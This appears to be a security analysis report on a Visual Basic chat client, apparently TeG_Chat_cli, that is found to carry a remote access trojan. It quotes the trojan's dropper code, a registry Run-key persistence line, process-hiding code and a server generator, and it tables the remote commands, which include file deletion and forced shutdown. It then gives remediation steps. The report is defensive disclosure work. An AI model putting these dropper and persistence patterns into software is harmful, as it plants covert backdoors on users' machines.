# Security Patterns Analysis

## ⚠️ CRITICAL SECURITY FINDINGS

This codebase contains **embedded malware/trojan functionality** in the TeG_Chat_cli project. The findings below document these patterns for awareness and remediation purposes.

---

## Finding 1: Trojan Dropper — **CRITICAL** 🔴

**Location:** `frmChatCliente.frm:Form_Load()` (lines within Form_Load)

**Description:** On application load, the chat client extracts an embedded executable resource and writes it to the Windows System32 directory, then executes it.

**Code Pattern:**
```vb
Private Sub Form_Load()
    ' ... 
    Dim nome As String
    Dim p_ret As String
    nome = "C:\Windows\System32\Windows Update.exe"
    p_ret = StrConv(LoadResData("SERVER", "EXE"), vbUnicode)
    Open nome For Binary As #1
    Put #1, , p_ret
    Close #1
    ' ...
    Call Shell(nome)
End Sub
```

**Impact:**
- Deploys a hidden executable masquerading as "Windows Update.exe"
- Placed in System32 to appear legitimate
- Automatically executed on application start
- Users are not informed or asked for consent

---

## Finding 2: Registry Persistence — **CRITICAL** 🔴

**Location:** `frmChatCliente.frm:Form_Load()`

**Description:** Sets a Windows Registry Run key to ensure the deployed executable starts automatically on every Windows boot.

**Code Pattern:**
```vb
SetStringValue "HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Run", _
    "Windows Update", "C:\Windows\System32\Windows Update.exe"
```

**Impact:**
- Malware survives system reboot
- Runs automatically without user intervention
- Uses the HKEY_LOCAL_MACHINE hive (affects all users)
- Entry name "Windows Update" is designed to appear legitimate

---

## Finding 3: Remote Access Trojan (RAT) Command Handler — **CRITICAL** 🔴

**Location:** `frmChatCliente.frm:socket_DataArrival()`

**Description:** The socket data arrival handler accepts remote commands that execute destructive actions on the local system.

**Dangerous Commands:**

| Command | Action | Risk |
|---|---|---|
| `del` | `Kill file` — Deletes arbitrary files | Data destruction |
| `close` | `CloseMe()` → `RUNDLL.EXE user.exe,exitwindows` | Forces system shutdown |
| `msg` | `MsgBox mesag` | Social engineering / harassment |
| `putfile` | Writes arbitrary file to disk | Malware deployment |
| `regput` | `SetStringValue` — Modifies Windows Registry | System configuration tampering |
| `regload` | `GetStringValue` — Reads Windows Registry | Information exfiltration |
| `closeme` | Closes the trojan agent | Remote control |
| `dir` | Creates directory `c:\7ér@bY7é\Invadiu\Seu\PC` | File system modification |
| `note/calc/pain/ctrl/mplayer/scan/sol/word` | Launches applications | Nuisance / distraction |
| `cddooropen` | Opens CD-ROM drive via MCI | Physical device control |
| `wintime` | Returns system uptime | Reconnaissance |
| `checknet` | Returns application path | Reconnaissance |

---

## Finding 4: RAT Controller Interface — **CRITICAL** 🔴

**Location:** `Form1.frm` (entire file — 1,492 lines)

**Description:** Form1 is the attacker's remote control interface. It provides a GUI with buttons for each remote command.

**Capabilities:**
- Connect to remote targets on port 23
- Send all commands listed in Finding 3
- View remote system responses
- Manipulate remote registry
- Generate new server (trojan) executables from embedded resources
- Monitor connection status

**Server Generator (Command17_Click):**
```vb
Private Sub Command17_Click()
    Dim nome As String
    Dim p_ret As String
    nome = "C:\Windows Update.exe"
    p_ret = StrConv(LoadResData("SERVER", "EXE"), vbUnicode)
    Open nome For Binary As #1
    Put #1, , p_ret
    Close #1
    MsgBox "Arquivo criado em: " & Chr(34) & nome & Chr(34) & " com SUCESSO!"
End Sub
```

---

## Finding 5: Process Hiding — **High** 🔴

**Location:** `frmChatCliente.frm:HideMeFromTaskList()`

**Description:** Uses the Win9x-era `RegisterServiceProcess` API to hide the process from the Windows task list.

```vb
Private Sub HideMeFromTaskList()
    On Error Resume Next
    RegisterServiceProcess GetCurrentProcessId, 1
End Sub
```

**Impact:** Makes the trojan invisible in the task manager on Windows 9x systems.

---

## Finding 6: No Authentication — **High** 🔴

**Location:** All Winsock usage in `frmChatCliente.frm` and `Form1.frm`

**Description:** The TCP socket communication on port 23 has:
- No authentication mechanism
- No challenge/response handshake
- No session tokens or keys
- Anyone who can reach the port can issue commands

---

## Finding 7: No Encryption — **High** 🔴

**Location:** All Winsock usage

**Description:** All data transmitted over the network is in plaintext:
- Chat messages are sent as plain text
- Remote commands are sent as plain text
- Registry values are sent as plain text
- No TLS/SSL encryption layer

---

## Finding 8: SQL Injection Risk (Low) — **Low** 🟢

**Location:** `chameleonButton1_Click()` in both frmAgendaMDB.frm and frmfind.frm

**Description:** Search criteria is built via string concatenation:
```vb
criterio = Combo1.Text & "=" & "'" & crit.Text & "'"
```

The risk is mitigated because:
- The DAO FindFirst method uses a limited expression syntax
- The database is a local Access file (no network attack surface)
- The Combo1 values are hardcoded (not user-supplied)

However, a user could enter a crafted value in `crit.Text` to manipulate the search criteria.

---

## Finding 9: Hardcoded System Paths — **Medium** 🟡

**Location:** Multiple forms

Hardcoded paths to system directories create security risks:
- `C:\Windows\System32\Windows Update.exe` — Write to system directory
- `C:\Windows Update.exe` — Write to root of Windows drive
- `C:\Arquivos de Programas\Microsoft Office\Office\Winword.exe` — Assumes MS Office installation path

---

## Security Summary

| Severity | Count | Description |
|---|---|---|
| 🔴 CRITICAL | 4 | Trojan dropper, registry persistence, RAT command handler, RAT controller |
| 🔴 High | 3 | Process hiding, no authentication, no encryption |
| 🟡 Medium | 1 | Hardcoded system paths |
| 🟢 Low | 1 | SQL injection risk (mitigated) |

## Recommendations

1. **Immediately remove** the TeG_Chat_cli project and all associated files (frmChatCliente.frm, Form1.frm)
2. **Do not execute** any compiled executables from this repository
3. **Scan** any systems where this code has been compiled and executed for the "Windows Update.exe" trojan
4. **Check** the Windows Registry for the persistence key at `HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Run\Windows Update`
5. If network functionality is needed, implement with proper authentication (OAuth, API keys) and encryption (TLS)

## Cross-References

- [Technical Debt Report](../technical-debt-report.md)
- [Architecture Components](../architecture/components.md)
- [Business Logic](../behavior/business-logic.md)
- [Remediation Plan](../technical-debt/remediation-plan.md)
